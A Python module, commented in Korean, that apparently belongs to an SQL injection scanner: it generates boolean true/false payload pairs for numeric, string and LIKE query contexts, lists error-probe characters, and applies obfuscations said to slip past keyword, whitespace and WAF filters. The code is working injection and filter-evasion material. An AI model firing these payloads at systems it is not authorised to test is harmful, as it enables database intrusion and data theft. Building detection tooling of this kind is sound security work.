"""SQLi 페이로드 생성 — 컨텍스트 인식 + 표현 변형(obfuscation).

입력이 SQL 에 들어가는 위치(컨텍스트)마다 뚫는 모양이 다르다:
  - numeric : WHERE id = 1            → 따옴표 불필요 (1 AND 1=1)
  - string  : WHERE name = 'x'        → 따옴표로 문자열을 닫고 조건 추가 (x' AND '1'='1)
  - like    : WHERE name LIKE '%x%'   → 와일드카드(%)+따옴표 닫고 주석으로 뒤 제거

또한 같은 공격을 **다르게 표현**하면 단순 필터(공백/키워드 차단)를 우회할 수 있다.
  - none          : 원형
  - comment_space : 공백을 /**/ 주석으로 치환  (공백 차단 필터 우회)
  - case          : 키워드 대소문자 섞기        (키워드 대소문자 매칭 필터 우회)

detector 는 (컨텍스트 × 표현) 조합을 순서대로 시도하고, 어떤 조합에서 신호가 났는지 기록한다.
"""

from __future__ import annotations

import re
from dataclasses import dataclass
from typing import Callable


@dataclass
class BooleanPair:
    """불리언 기반용 참/거짓 페이로드 쌍."""

    context: str
    true_payload: str
    false_payload: str


def boolean_pairs(base: str) -> list[BooleanPair]:
    """기준값(base)을 받아 컨텍스트별 참/거짓 페이로드 쌍을 생성."""
    return [
        BooleanPair("numeric", f"{base} AND 1=1", f"{base} AND 1=2"),
        BooleanPair("string", f"{base}' AND '1'='1", f"{base}' AND '1'='2"),
        BooleanPair("like", f"{base}%' AND '1'='1' -- ", f"{base}%' AND '1'='2' -- "),
    ]


# 오류 기반 프로브 (컨텍스트별로 구조를 깨는 문자)
ERROR_PROBES = ["'", '"', "')", "`", "'))"]


def _swap_keyword_case(s: str) -> str:
    """AND/OR/SELECT 등 키워드의 대소문자를 섞어 단순 매칭 필터를 피한다."""
    def repl(m: re.Match) -> str:
        w = m.group(0)
        return "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(w))

    return re.sub(r"[A-Za-z]{2,}", repl, s)


# 표현 변형(obfuscation) 함수들
#  - double_url_encode: 따옴표를 %27/%22 로 미리 바꿔둠. 요청 시 HTTP 계층이 '%'를
#    한 번 더 인코딩(%25..)해 **이중 인코딩**이 되어, 1차 디코드만 검사하는 WAF 를 우회.
OBFUSCATIONS: dict[str, Callable[[str], str]] = {
    "none": lambda s: s,
    "comment_space": lambda s: s.replace(" ", "/**/"),
    "case": _swap_keyword_case,
    "double_url_encode": lambda s: s.replace("'", "%27").replace('"', "%22"),
}


def obfuscate(payload: str, name: str) -> str:
    return OBFUSCATIONS[name](payload)
